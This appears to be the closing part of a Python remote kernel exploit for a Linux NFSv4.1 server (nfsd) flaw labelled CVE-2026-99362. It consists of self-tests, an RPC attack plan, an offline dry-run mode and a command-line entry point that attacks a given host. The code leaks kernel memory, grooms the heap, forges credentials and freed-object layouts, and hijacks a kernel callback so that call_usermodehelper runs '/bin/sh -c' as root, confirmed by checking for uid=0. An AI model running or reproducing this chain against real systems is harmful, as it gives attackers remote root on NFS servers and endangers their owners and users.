        (st["gi"] == GROUP_INFO and st["uid"] == 0xFFFFFFFF, "store 2 forges the AUTH_NULL cred (gi=IDT page)"),
        (slot_ok_for_replay(st), "armed slot passes slot_ok_for_replay()"),
        (replay_candidates(10067)[0] == MARKSEQ and 0 in replay_candidates(10067)
         and MARKSEQ + 1 not in replay_candidates(10067),
         "replay candidates = [MARKSEQ, 0], never sl_seqid+1"),
        (len(C2.build_mark(MARK_L)) == 21 and d32(C2.build_mark(MARK_L), 1) == 0xFFFFFFFE and
         d32(C2.build_mark(MARK_L), 5) == 0xFFFFFFFE and q64(C2.build_mark(MARK_L), 9) == GROUP_INFO,
         "mark tag: 21 B, uid/gid 0xFFFFFFFE, gi=IDT page"),
    ])

    print("[2] marks: page-safe, freepointer-safe")
    w2 = synth_world()
    fp = w2.read(w2.page + TAIL_OFF + C2.SL_FREEPTR, 8)
    w2.store(pre, C2.build_mark(MARK_L), 10067, MARK_COPY)
    w2.store([i for i, o in w2.perm.items() if o == TAIL_OFF][0], C2.build_mark(MARK_L), 10067, MARK_COPY)
    s.all([(w2.read(w2.page + TAIL_OFF + C2.SL_FREEPTR, 8) == fp,
         "the 68 B mark copy never reaches the freepointer at Succ+0x30"),
        (TAIL_OFF + 0x47 + MARK_COPY == 0xFEB <= 0x1000, "marking the tail slot stays inside the page"),
        (not store_is_page_safe(TAIL_OFF, 32 + SHORT_L + 0x20),
         "a 64 B tag store on the tail would cross (store() gate)"),
    ])

    print("[3] geometry, grid, window-base vote")
    geo, gea = geometry(w.blob()), geometry(wa.blob())
    base, votes = C2.vote_window_base(wa.blob(), C2.parse_slots(wa.blob()))
    s.all([(len(w.blob()) == 4096 and geo["tail"] and geo["n"] == 0 and
         geo["boundary"] == 89 and geo["succ_off"] == 0xF60,
         "tail geometry: 0 slot records, boundary 89, succ_off 0xF60"),
        (gea["n"] == 4 and gea["succ_off"] == 0xDE0 and not gea["tail"] and
         gea["boundary"] == 0x1000 - 0xE27, "0xDE0 -> 4 records, boundary 0x1d9"),
        ([r["o"] for r in gea["records"]] == [0x19, 0x79, 0xD9, 0x139], "records sit on the 0x19 + 0x60k grid"),
        (grid_ok(gea["records"]) and not grid_ok([dict(o=0x19), dict(o=0x7A)]),
         "grid_ok accepts 0x60 spacing and rejects 0x61"),
        (len(C2.parse_slots(wa.blob())) == 4, "chain2.parse_slots agrees"),
        (base == wa.page + 0xDE0 + 0x47 and len(votes) >= 1, "window-base vote recovers win_base exactly"),
        (assert_window(wa.blob(), base)["succ_off"] == 0xDE0, "assert_window accepts the matching base"),
        (assert_window(w.blob(), w.page + 0xFA7, tail=True)["tail"],
         "assert_window(tail=True) accepts the 0xF60 window"),
        (padding_identity(wa.blob(), base, w.blob()) is True,
         "padding identity ties the tail window to the same page"),
    ])
    w5 = synth_world()
    succ5 = {i: w5.succ_of(i) for i in w5.perm}
    tail_idx = [i for i, o in w5.perm.items() if o == TAIL_OFF][0]
    offs5 = chain_from_succ(succ5, tail_idx, TAIL_OFF)
    pred5, tail5 = find_tail_pair(succ5, offs5)
    s.all([
        (sorted(offs5.values()) == [SLOT_STRIDE * i for i in range(SLOTS_PER_PAGE)],
         "chain_from_succ labels all 42 slots 0x000..0xF60 from one calibration"),
        (tail5 == tail_idx and offs5[pred5] == PRED_OFF and
         succ5[pred5] == tail_idx and w5.succ_of(pred5) == tail_idx,
         "find_tail_pair returns the 0xF00 writer whose successor is the tail"),
        (find_tail_pair(succ5, {k: v for k, v in offs5.items() if k != tail_idx})
         == (None, None), "find_tail_pair refuses an uncalibrated chain"),
    ])
    other = synth_world()
    other.mem[SLOT_PAGE_USED] = 0xAA
    s.ck(padding_identity(wa.blob(), base, other.blob()) is False, "padding identity separates two different pages")
    s.raises(C2.Refuse, lambda: assert_window(wa.blob(), base + 0x60),
             "assert_window refuses a base that disagrees with the geometry")
    s.raises(C2.Refuse, lambda: assert_window(wa.blob(), base, tail=True),
             "assert_window(tail=True) refuses a mid-page window")

    print("[4] page records: group_info / conn / freed / foreign")
    w.put_group_info(w.page_base + C64 * 20, 10, freed=True)
    w.write(w.page_base + C64 * 30, b"victim-foreign-data".ljust(C64, b"!"))
    w.put_conn(w.page_base + C64 * 40, 0xFFFF888100200000, 0xFFFF888100300000)
    view = PageView(w.blob(), NEXT_PAGE_OFF, w.page_base)
    conn = view.conn(40)
    s.all([(view.kind(10) == "group_info" and view.gi(10) == ("live", 0), "chunk 10 is our live 14-gid group_info #0"),
        (view.kind(20) == "freed" and view.gi(20)[0] == "freed",
         "a freed group_info (freepointer at +0x20) is 'freed'"),
        (view.kind(30) == "foreign" and view.kind(55) == "zero" and
         view.kind(62) == "absent", "foreign / zero / absent classification"),
        (view.runs(3)[0] == list(range(10, 20)) and 20 not in view.runs(3)[1],
         "the 3+ run 10..19 is stopped by the freed chunk 20"),
        (conn is not None and conn["singleton"] and
         conn["xpt_off"] == XPT_USERS_OFF, "conn: singleton xpt_users 0x1e0"),
        (conn["pers_ok"] and conn["pers"] == 0xFFFF888100300000 + SE_CONNS_OFF, "conn: cn_persession == se_conns"),
        (C2.in_mod(conn["cb"]) and conn["flags"] == 0, "conn: cb in nfsd.ko"),
    ])

    print("[5] target acquisition")
    w3 = synth_world()
    tg = acquire_target(w3.blob(), w3.page_base)
    s.all([(tg is not None and tg["A"] == w3.page_base + C64 * 10, "A is the lowest chunk of the run"),
        (tg["S"] == tg["A"] + C64 and tg["T"] == tg["A"] + 2 * C64, "S=A+0x40, T=A+0x80"),
        (acquire_target(bytes(0x59) + bytes(0x1000), 0xFFFF888100001000) is None, "no run -> no target"),
    ])

    print("[6] free / reclaim planning (LIFO)")
    a = w3.page_base + C64 * 10
    pairs = [(3, 11), (5, 8), (1, 9), (7, 12)]
    plan = plan_forge_pairs(pairs, [a + 0x80, a + 0x40, a])
    s.all([([p["name"] for p in plan] == ["T", "S", "A"], "plan names T,S,A in descending address order"),
        ([p["addr"] for p in plan] == [a + 0x80, a + 0x40, a],
         "the highest address gets the lowest destination index"),
        ([p["dst_idx"] for p in plan] == sorted(p["dst_idx"] for p in plan),
         "destination indices ascend with the free order"),
        (len({p["src_idx"] for p in plan} | {p["dst_idx"] for p in plan}) == 6, "the three pairs are disjoint"),
        (reclaim_order(plan) == ["A", "S", "T"], "LIFO allocation (= OPEN) order is A,S,T"),
    ])
    s.raises(ValueError, lambda: plan_forge_pairs(pairs, [a, a, a + 0x80]), "duplicate target address rejected")
    s.raises(ValueError, lambda: plan_forge_pairs(pairs[:2], [a, a + 0x40, a + 0x80]), "fewer than 3 pairs rejected")

    print("[7] reclaim state machine")
    t3 = dict(A=a, S=a + C64, T=a + 2 * C64)
    want = synth_layouts(w3, dict(t3, xp=0xFFFF888100200000, ses=0xFFFF888100300000))
    v3 = lambda: PageView(w3.blob(), NEXT_PAGE_OFF, w3.page_base)
    s.ck(repair_actions(t3, v3(), want, set()) == [], "clean window -> no action")
    w3.write(a + C64, bytes(C64))
    s.ck(repair_actions(t3, v3(), want, set())[0]["open"] == "S", "a zeroed S -> kfree(S) + OPEN(layout_S)")
    w3.write(a, bytes(C64))
    s.ck("abort" in repair_actions(t3, v3(), want, {a})[0], "an address already freed -> abort (never free twice)")
    w3.put_conn(a, 0xFFFF888100200000, 0xFFFF888100300000)
    s.ck("conn" in repair_actions(t3, v3(), want, set())[0]["abort"],
         "A came back as a conn -> abort, never kfree again")
    w3.put_group_info(w3.page_base + C64 * 12, 2)
    s.ck(any("abort" in x for x in repair_actions(t3, v3(), want, set())),
         "a live group_info at T -> abort (dangling reference)")
    s.ck("abort" in repair_actions(t3, v3(), want, set(), max_repairs=0)[-1], "repair budget 0 -> abort")

    print("[8] layouts and the trigger pre-flight")
    la, ls, lt = want["A"], want["S"], want["T"]
    sh = C2.KTEXT + 0x22400000 + C2.SH_OFF
    s.all([(q64(la, C2.CN_CB) == C2.KTEXT + 0x22400000 + C2.CUMH_OFF,
         "layout_A callback = call_usermodehelper_exec_work(slide)"),
        (q64(la, C2.CN_NX) == q64(la, C2.CN_PR) == 0xFFFF888100200000 + XPT_USERS_OFF,
         "layout_A xpt_users links = the singleton head"),
        (q64(la, C2.CN_FLAGS) == 0, "layout_A complete/cn_flags = NULL"),
        (q64(ls, 0) == sh and q64(ls, 8) == t3["T"] and q64(ls, 0x10) == t3["T"] + 0x18, "layout_S path/argv/envp"),
        (d32(ls, 0x18) == 0 and q64(ls, 0x20) == 0 and q64(ls, 0x28) == 0, "layout_S wait/init/cleanup = 0"),
        (q64(lt, 0) == sh and q64(lt, 8) == t3["T"] + 0x20 and
         q64(lt, 0x10) == t3["T"] + 0x23 and q64(lt, 0x18) == 0,
         "layout_T argv[] array"),
        (lt[0x20:0x23] == b"-c\x00" and lt[0x23:0x23 + len(CMD)] == CMD and
         lt[0x23 + len(CMD)] == 0, "layout_T '-c' + command + NUL"),
        (C2.chunk_matches(lt, want["T"], "T") and
         not C2.chunk_matches(lt, ls, "S"), "chunk_matches identifies the layouts"),
        ([C2.classify_chunk(want[k]) for k in "AST"] ==
         ["layout_A", "layout_S", "layout_T"], "classify_chunk recognises all 3"),
        (C2.assert_trigger_ready(la, ls, lt, a, a + C64, a + 2 * C64, 0xFFFF888100200000, 0x22400000, CMD),
         "assert_trigger_ready passes on the forged triple"),
        (C2.assert_slide(0x22400000), "aligned slide accepted"),
    ])
    s.raises(ValueError, lambda: C2.build_layout_T(a, sh, b"x" * 21), "layout_T rejects a 21-byte command")
    s.raises(C2.Refuse, lambda: C2.assert_trigger_ready(
        la, ls, lt, a, a + C64, a + 2 * C64, 0xFFFF888100200000, 0x22600000, CMD),
        "wrong slide -> trigger refused")
    bad_wait = bytearray(ls)
    C2.put32(bad_wait, 0x18, 2)
    s.raises(C2.Refuse, lambda: C2.assert_trigger_ready(
        la, bytes(bad_wait), lt, a, a + C64, a + 2 * C64, 0xFFFF888100200000,
        0x22400000, CMD), "wait=UMH_WAIT_PROC -> trigger refused")
    s.raises(C2.Refuse, lambda: C2.assert_slide(None), "unknown slide refused")
    s.raises(C2.Refuse, lambda: C2.assert_slide(0x22400001), "unaligned slide refused")

    print("[9] abort paths of the assert / trigger model")
    ws = C2.parse_slots(synth_world(succ_off=0xDE0).blob())
    s.all([(C2.simulate_xpt_users([(a, la), (a + C64, ls), (a + 2 * C64, lt)], 0xFFFF888100200000 + XPT_USERS_OFF,
                               a + C2.CN_NX)["head_empty_after"],
         "call_xpt_users: singleton unlink then callback"),
        (len(ws) == 4, "the 0xDE0 window shows 4 slot records for the free gate"),
    ])
    freed_a = bytearray(la)
    C2.put64(freed_a, C2.C64_FREEPTR, 0x1AC0E7B9AF36A955)
    s.raises(C2.ListBug, lambda: C2.simulate_xpt_users([(a, bytes(freed_a)), (a + C64, ls), (a + 2 * C64, lt)],
        0xFFFF888100200000 + XPT_USERS_OFF, a + C2.CN_NX),
        "an unreclaimed A (freepointer at +0x20) is a DEBUG_LIST BUG")
    info = C2.simulate_umh([(a, la), (a + C64, ls), (a + 2 * C64, lt)], a, sh, CMD)
    s.all([(info["path_is_sh"] and info["argv"] == [b"/bin/sh", b"-c", CMD],
         "kernel_thread(/bin/sh -c 'id>/srv/nfs/shared/r')"),
        (info["env0"] == 0 and info["wait"] == 0 and info["init"] == 0, "wait=0, init=NULL, envp[0]=NULL"),
    ])
    s.raises(C2.Refuse, lambda: C2.assert_free_targets(
        wa.blob(), base, dict(A=ws[0]["gi"], S=ws[0]["gi"] + C64, T=ws[0]["gi"] + 2 * C64, conn=dict(
                                  cb=C2.MODLO, xp=0xFFFF888100200000,
                                  ses=0xFFFF888100300000, flags=0, nx=0, pr=0,
                                  pers=0, persp=0,
                                  se_conns=0xFFFF8881003000 + SE_CONNS_OFF,
                                  singleton=False, xpt_off=None, o=0),
                              blob_o=0), ws),
        "a slot still pointing at A blocks the free")

    print("[10] store()/mark() guards (state machine, no socket)")
    ch = chain_stub()
    s.raises(C2.Refuse, lambda: ch.store(b"V" * 16, 2, b"x"), "store() refuses a slot with an unknown successor")
    ch.tainted.add((b"V" * 16, 1))
    s.raises(C2.Refuse, lambda: ch.store(b"V" * 16, 1, b"x"), "store() refuses a slot whose cred is GROUP_INFO")
    s.ck(ch.store(b"V" * 16, 0, b"x") == 0 and ch.cn.calls[-1]["seqid"] == 1 and ch.seqid[(b"V" * 16, 0)] == 2,
         "store(): first cachethis=1 store uses seqid 1 and bumps it")
    ch.store(b"V" * 16, 0, b"x")
    s.ck(ch.cn.calls[-1]["seqid"] == 2, "store(): the next store uses seqid 2")
    ch2 = chain_stub(E_MISORDERED)
    ch2.mark(b"V" * 16, 0)
    s.ck([x["seqid"] for x in ch2.cn.calls] == [1, 2, 3], "mark() retries seqid, +1, +2 on SEQ_MISORDERED")
    ch3 = chain_stub(E_CONN_NOT_BOUND)
    ch3.succ[3] = 4
    s.ck(ch3.mark(b"V" * 16, 3) == E_CONN_NOT_BOUND and len(ch3.cn.calls) == 1 and
         model_seqid(E_CONN_NOT_BOUND) + 1 == MARKSEQ + 1,
         "mark(): a 10067 reply is accepted first try (Succ needs MARKSEQ+1)")
    ch4 = chain_stub()
    ch4.seqid[(b"W" * 16, 0)] = MARKSEQ + 1        # what a 10067 mark leaves
    s.raises(C2.Refuse, lambda: ch4.store(b"W" * 16, 0, b"x", succ={7: 8}),
             "store(succ=...) refuses a slot absent from the given map")
    s.ck(ch4.store(b"W" * 16, 0, b"x", succ={0: 9}) == 0 and ch4.store(b"W" * 16, 0, b"x", succ={0: 9}) == 0 and
         [c["seqid"] for c in ch4.cn.calls] == [MARKSEQ + 1, MARKSEQ + 2] and
         ch4.seqid[(b"W" * 16, 0)] == MARKSEQ + 3,
         "a vehicle store uses its own pair map and the seqid discovery left")

    print("[11] wire encoding (the bytes every RPC builder emits)")
    u32b = lambda b, o: struct.unpack_from(">I", b, o)[0]          # noqa: E731
    cred = cred_unix(0, 0, [1, 2])
    cs = build_create_session(0x1122334455667788, 3, MAXRESP_CACHED, MAXREQS)
    msg = rpc_msg(0x1234, compound(b"", [cs]), cred)
    seq = op_sequence(b"S" * 16, 1, 0, 7)
    s.all([(u32b(msg, 0) == 0x1234 and u32b(msg, 4) == 0 and u32b(msg, 8) == 2 and
         u32b(msg, 12) == 100003 and u32b(msg, 16) == 4 and u32b(msg, 20) == 1,
         "RPC header: xid, CALL, rpcver 2, program 100003, version 4, proc 1"),
        (u32b(msg, 24) == AUTH_UNIX and u32b(msg, 28) == len(cred) - 8,
         "AUTH_UNIX cred: flavor 1, length = the whole opaque body"),
        (len(seq) == 36 and u32b(seq, 0) == OP_SEQUENCE and seq[4:20] == b"S" * 16
         and u32b(seq, 20) == 1 and u32b(seq, 24) == 7 and u32b(seq, 32) == 0,
         "SEQUENCE = 36 B: opnum, sessionid, seqid, slot, highest, cachethis"),
        (len(cs) == 88 and u32b(cs, 0) == OP_CREATE_SESSION and u32b(cs, 12) == 3
         and u32b(cs, 32) == MAXRESP_CACHED and u32b(cs, 40) == MAXREQS,
         "CREATE_SESSION = 88 B; fore attrs cached at +32, maxreqs at +40"),
        (len(op_open(7, bytes(C64))) == 100 and u32b(op_open(7, bytes(C64)), 20) == 7 and
         u32b(op_open(7, bytes(C64)), 24) == 64,
         "OPEN = 100 B: opnum, opentype, seqid, clid, 64-byte owner name"),
    ])
    rep = (p32(E_OK) + p32(0) + p32(1) + p32(OP_CREATE_SESSION) + p32(0)
           + b"S" * 16 + p32(1) + p32(0) + chan_attrs(77, 9) + chan_attrs(0, 1))
    st_w, ops_w = walk(rep)
    s.ck(st_w == E_OK and len(ops_w) == 1 and u32b(rep, ops_w[0][2] + 36) == 77 and u32b(rep, ops_w[0][2] + 44) == 9,
         "walk() parses a CREATE_SESSION reply: cached +36, maxreqs +44")

    print("[12] plan / dry-run pipeline (pure)")
    s.all([(dry_run(None, None, quiet=True) == 0, "dry_run() on the synthetic tail window returns 0"),
        (dry_run(None, None, quiet=True, succ_off=0xDE0) == 0, "dry_run() on a mid-page window returns 0"),
        (plan_sequence(make_params("x", groom="none"))["rpcs"] > 1000, "the plan budgets the ~1800 discovery RPCs"),
        (len([1 for _n, _d, note in PARAM_SPEC if "[MEASURE]" in note]) >= 4,
         "every unmeasured lab value is tagged [MEASURE]"),
    ])
    print("\n[selftest] %d checks, %d failure(s)" % (s.n, len(s.bad)))
    for b in s.bad:
        print("  FAILED: %s" % b)
    return 0 if not s.bad else 1


# ---------------------------------------------------------------------------
# --plan / --params / --dry-run / main
# ---------------------------------------------------------------------------
SCENARIOS = {"no-groom": dict(groom="none"), "gi-groom": dict(groom="gi"),
             "conn-groom": dict(groom="conns"), "both": dict(groom="both")}


def plan_sequence(p):
    """The expected RPC sequence and budget for one adjacency/groom scenario."""
    n, v = p.victim_slots, p.vehicles
    gi = p.groom_gi_sessions * (1 + n) if p.groom in ("gi", "both") else 0
    cn = p.groom_conns if p.groom in ("conns", "both") else 0
    steps = [("P0", "EXCHANGE_ID + CREATE_SESSION(carrier, 4 slots, cached=%d)" % p.maxresp_cached, 2, "clientid, 0"),
        ("P0", "RECLAIM_COMPLETE + PUTROOTFH/LOOKUPs/GETFH + OPEN poll", 4, "0; grace 10013 -> 0"),
        ("P1", "CREATE_SESSION(victim, %d slots, cached=%d) + SEQ(i,1,ct=0) x %d"
         % (n, p.maxresp_cached, n), 1 + n, "0, no OOB copy"),
        ("P1", "mark(w) = SEQ(w, sq+1, cachethis=1, tag=21B)", n, "10067"),
        ("P1", "probe(k) = SEQ(k, 0x00532700) x %d per mark" % n, n * n, "10076 marked / 10063 clean"),
        ("P2", "arm(w): corrupt_tag(4096) + short_tag(42B, tag[0]=0xfa)", 2,
         "0 then 10067 -> sl_status 0xfa2a0000"),
        ("P2", "replay(t) = SEQ(t, 0x00532700, cachethis=1) AUTH_NULL", 1, "11002 + 4096 B window"),
        ("P2", "window-base vote, retry another writer", p.anchor_attempts, "vote"),
        ("P3", "arm+replay the 0xF00 writer (tail window)", 3, "blob[89:] = next physical page"),
        ("P4", "groom: %d BIND_CONN_TO_SESSION / %d group_info sessions" % (cn, p.groom_gi_sessions), cn + gi, "0"),
        ("P4", "re-leak + classify the watched page", p.target_attempts, ">=3 consecutive live group_infos"),
        ("P5", "slide2 vote over the collected windows", 0, "slide, else abort before any free"),
        ("P6", "vehicles: CREATE_SESSION + prime + discover", v *
         (1 + p.vehicle_slots + p.vehicle_slots ** 2), "3+ disjoint pairs each"),
        ("P6", "kfree(A): forge cr_principal=A + DESTROY(vehicle)", 2, "freed"),
        ("P7", "EXCHANGE_ID + CREATE_SESSION(1) per socket, re-leak each",
         p.conn_land_attempts * 3, "conn at A -> X identified"),
        ("P7", "free T,S,A + OPEN(layout) spray", 1 + p.reclaim_opens, "chunk_matches(A/S/T) from the blob"),
        ("P8", "re-leak + repair (kfree only what is not ours_live)", p.reclaim_rounds, "0 actions"),
        ("P8", "assert from the blob, close(X) only, read the proof", 5, "proof contains uid=0"),
    ]
    return dict(steps=steps, rpcs=sum(x[2] for x in steps))


def print_plan(p):
    pl = plan_sequence(p)
    print("plan: scenario=%s victim_slots=%d vehicles=%d groom=%s" % (p.groom, p.victim_slots, p.vehicles, p.groom))
    print("%-3s %-64s %6s  %s" % ("ph", "rpc", "count", "expected"))
    for ph, rpc, cnt, exp in pl["steps"]:
        print("%-3s %-64s %6s  %s" % (ph, rpc, cnt, exp))
    print("%-3s %-64s %6d" % ("", "TOTAL RPCs (upper bound)", pl["rpcs"]))
    print("irreversible actions and their gates:")
    for g in ("free A (P6)     <- re-leak + conn/singleton/persession asserts",
              "free T,S,A (P7) <- re-leak + chunk_matches + slide known",
              "repair kfree    <- re-leak + not a conn + not a group_info + not "
              "already freed",
              "close(X) (P8)   <- re-leak + assert_trigger_ready"):
        print("  %s" % g)
    return 0


def print_params(p):
    print("tunables (defaults measured on the lab where a source is quoted)")
    print("  %-20s %-30s %s" % ("name", "value", "note"))
    for name, _default, note in PARAM_SPEC:
        print("  %-20s %-30r %s" % (name, getattr(p, name), note.replace("[MEASURE] ", "[MEASURE] ")))
    print("  %-20s %-30r %s" % ("host", p.host, "target"))
    print("  %-20s %-30r %s" % ("port", p.port, "NFSv4.1 over TCP"))
    return 0


def dry_run(path, base, slide=None, quiet=False, succ_off=None):
    """Offline walkthrough of the window the chain needs.  Never touches a
    socket: with `path` it parses a saved 4096-byte window, without it, it
    builds the synthetic slot-page / next-page pair and runs the same pipeline."""
    say = (lambda *a, **k: None) if quiet else print
    synth = None
    if path:
        blob, src = open(path, "rb").read(), path
    else:
        synth = synth_world(TAIL_OFF if succ_off is None else succ_off)
        blob = synth.blob()
        base = synth.page + synth.succ_off + 0x47
        src = "synthetic: slot page %#x, succ_off 0x%03x" % (synth.page, synth.succ_off)
    say("blob          : %s (%d B)" % (src, len(blob)))
    geo = geometry(blob)
    say("geometry      : %d slot record(s) -> succ_off 0x%03x, next page at blob+%d"
        ", tail=%s" % (geo["n"], geo["succ_off"], geo["boundary"], geo["tail"]))
    say("slot records  : %s" % [(r["idx"], hex(r["o"])) for r in geo["records"]])
    if base is None:
        base, votes = C2.vote_window_base(blob, C2.parse_slots(blob))
        say("base vote     : %s (%d anchors)" % ("None" if base is None else hex(base), len(votes)))
    if base is None:
        say("              [!] no absolute base: the scanner needs the anchor "
            "leak's vote, and nothing irreversible may run (SPEC2 I4)")
        return 2
    try:
        assert_window(blob, base, tail=bool(geo["tail"]))
    except C2.Refuse as exc:
        say("window gate   : REFUSED (%s)" % exc)
        return 2
    say("window gate   : ok (base matches the geometry)")
    page_base = base - (base & 0xFFF) + 0x1000
    view = PageView(blob, NEXT_PAGE_OFF, page_base)
    kinds = {}
    for k in range(len(view.raw) // C64):
        kinds[view.kind(k)] = kinds.get(view.kind(k), 0) + 1
    say("watched page  : %#x (%d B visible) %s" % (page_base, len(view.raw), kinds))
    for run in view.runs(3):
        say("  3+ run      : chunks %s" % run[:6])
    tgt = acquire_target(blob, page_base)
    if tgt is None:
        say("target        : none (no >=3 consecutive live 14-gid group_infos)")
        return 1
    say("target        : A=%#x S=%#x T=%#x" % (tgt["A"], tgt["S"], tgt["T"]))
    say("free plan     : %s" % [(x["name"], hex(x["addr"]), x["dst_idx"]) for x in plan_forge_pairs([(i, i + 1)
                                                           for i in range(3, 8)],
                                                          [tgt["T"], tgt["S"],
                                                           tgt["A"]])])
    sl = slide if slide is not None else S2.vote_slide2(blob)
    say("slide         : %s" % ("none -- the run aborts before any free (this "
                                "window has no core-text pointer)" if sl is None
                                else "%#x" % sl))
    say("next          : %s" % ("P4 groom -> target -> P5 slide -> P6 land" if geo["tail"] else
                                "arm the 0xF00 writer for the tail window"))
    return 0


def main(argv=None):
    ap = argparse.ArgumentParser(description="CVE-2026-99362 remote-only chain (nfsd NFSv4.1 slot OOB)")
    ap.add_argument("host", nargs="?", help="nfsd host (omit for offline modes)")
    ap.add_argument("port", nargs="?", type=int, default=2049)
    ap.add_argument("--selftest", action="store_true", help="offline checks")
    ap.add_argument("--dry-run", nargs="?", const="", metavar="BLOB",
                    help="offline walkthrough (synthetic, or a saved window)")
    ap.add_argument("--plan", action="store_true", help="print the RPC sequence")
    ap.add_argument("--params", action="store_true", help="print every tunable")
    ap.add_argument("--scenario", default="gi-groom", choices=sorted(SCENARIOS))
    ap.add_argument("--base", type=lambda s: int(s, 0))
    ap.add_argument("--slide", type=lambda s: int(s, 0))
    ap.add_argument("--no-trigger", action="store_true")
    ap.add_argument("--json", metavar="PATH")
    for name, default, _note in PARAM_SPEC:
        if name in ("groom", "no_trigger", "cmd", "export", "proof"):
            continue
        ap.add_argument("--" + name.replace("_", "-"), dest=name, type=type(default))
    a = ap.parse_args(argv)
    if a.selftest:
        return selftest()
    if a.params:
        return print_params(_params(a))
    if a.plan:
        return print_plan(_params(a, SCENARIOS[a.scenario]))
    if a.dry_run is not None:
        return dry_run(a.dry_run or None, a.base, a.slide)
    if not a.host:
        print(__doc__.strip())
        return 2
    try:
        import resource
        resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
    except Exception:                                   # noqa: BLE001
        pass
    try:
        ch = Chain(_params(a))
    except OSError as exc:
        print("[!] cannot open the control transport to %s:%d: %s" % (a.host, a.port, exc))
        return 2
    rc = ch.run()
    if a.json:
        with open(a.json, "w") as fh:
            json.dump(ch.rd, fh, indent=1)
    return rc


def _params(a, extra=None):
    kw = dict(extra or {}, no_trigger=a.no_trigger)
    for name, _default, _note in PARAM_SPEC:
        if getattr(a, name, None) is not None:
            kw[name] = getattr(a, name)
    return make_params(a.host, a.port, **kw)


if __name__ == "__main__":
    sys.exit(main())
